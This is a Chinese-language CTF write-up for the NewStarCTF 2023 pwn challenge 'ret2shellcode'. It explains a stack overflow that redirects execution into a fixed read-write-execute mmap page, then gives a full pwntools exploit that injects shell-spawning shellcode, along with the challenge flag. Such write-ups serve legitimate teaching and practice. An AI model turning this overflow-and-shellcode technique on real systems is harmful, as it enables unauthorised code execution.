---
title: NewStarCTF 2023 公开赛道 ret2shellcode 题解
tags:
  - CTF
  - 平台：CTF2
  - 题解
  - pwn
  - ret2shellcode
  - mmap
categories:
  - - CTF题解
    - Pwn
date: 2026-12-06 21:43:13
---


# NewStarCTF 2023 公开赛道 ret2shellcode 题解

## 0x00 题目元数据

| 项目 | 信息 |
| --- | --- |
| 来源 | NewStarCTF 2023 公开赛道（ret2shellcode） |
| Arch | `amd64-64-little` |
| RELRO | `Full RELRO` |
| Stack（Canary） | `No canary found` |
| NX | `NX enabled` |
| PIE | `PIE enabled` |
| Stripped | `No` |
| libc | 不适用（纯 ret2shellcode） |
| 远端 | `005e6e79ecaca906e74ab42d.tcp-ctf2.dasctf.com:9999`（TLS，SNI=host） |

## 0x01 思路

`main` 一开始就 `mmap` 了一块固定地址：

```c
int main()
{
  char v4[40];   // [rbp-30h]
  void *buf;

  init();
  buf = mmap((void *)0x233000, 0x1000uLL, 7, 34, -1, 0LL);
  puts("Hello my friend.Any gift for me?");
  read(0, buf, 0x100uLL);          // 第一次输入写到 mmap 出来的页
  puts("Anything else?");
  read(0, v4, 0x100uLL);           // 第二次输入在栈上，可溢出
  puts("Ok.See you!");
  return 0;
}
```

`mmap` 的第三个参数是 `7`，也就是 `PROT_READ | PROT_WRITE | PROT_EXEC`，这块页可读可写可执行，地址固定为 `0x233000`。

`v4` 位于 `rbp-0x30`，到返回地址的偏移为 **0x38**。NX 只限制栈，不限制这块显式申请的可执行页，所以把 shellcode 写进 `0x233000`，再让返回地址跳到那里即可。PIE 不影响这里，`0x233000` 是写死的绝对地址。

## 0x02 利用

第一次 `read` 发送 `asm(shellcraft.sh())`；第二次 `read` 发送 `b'a' * 0x38 + p64(0x233000)`。

需要注意一下两个问题：

- 两次 `read` 之间要先等第二个提示出现再发，否则两次输入会被同一次 `read` 读走。
- 第一次输入的 shellcode 不要超过 `0x100` 字节，`read` 只读 256 字节。

## 0x03 EXP

```python
#!/bin/python
# _*_ coding: utf-8 _*_

from os import path

from pwn import *

context(arch='amd64', os='linux')
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'
context.binary = './pwn'
e = ELF('./pwn')
libc = e.libc
host = "005e6e79ecaca906e74ab42d.tcp-ctf2.dasctf.com"
port = 9999
if args['RE']:
    io = remote(host, port, ssl=bool(args['SSL']), sni=host)
else:
    io = process('./pwn')


def debug(gdbscript=''):
    if args.GDB:
        gdb.attach(io, gdbscript=gdbscript)


def bp():
    if args.GDB:
        pause()


sa = lambda s, d: io.sendafter(s, d)
sla = lambda s, d: io.sendlineafter(s, d)
sl = lambda d: io.sendline(d)
sd = lambda d: io.send(d)
ru = lambda s: io.recvuntil(s)
rc = lambda n: io.recv(n)
rl = lambda: io.recvline()
ti = lambda: io.interactive()
lg = lambda s, v: log.info('\033[1;32m %s --> 0x%x \033[0m' % (s, v))


def main():
    SHELLCODE = asm(shellcraft.sh())
    TARGET = 0x233000
    OFF = 0x30 + 0x8

    ru(b'for me?')
    sd(SHELLCODE)

    ru(b'else?')
    sd(b'a' * OFF + p64(TARGET))


if __name__ == '__main__':
    main()
    ti()
```

## 0x04 Flag

```
CTF2{c66756f1-bedd-44ea-a85a-9837a531971d}
```
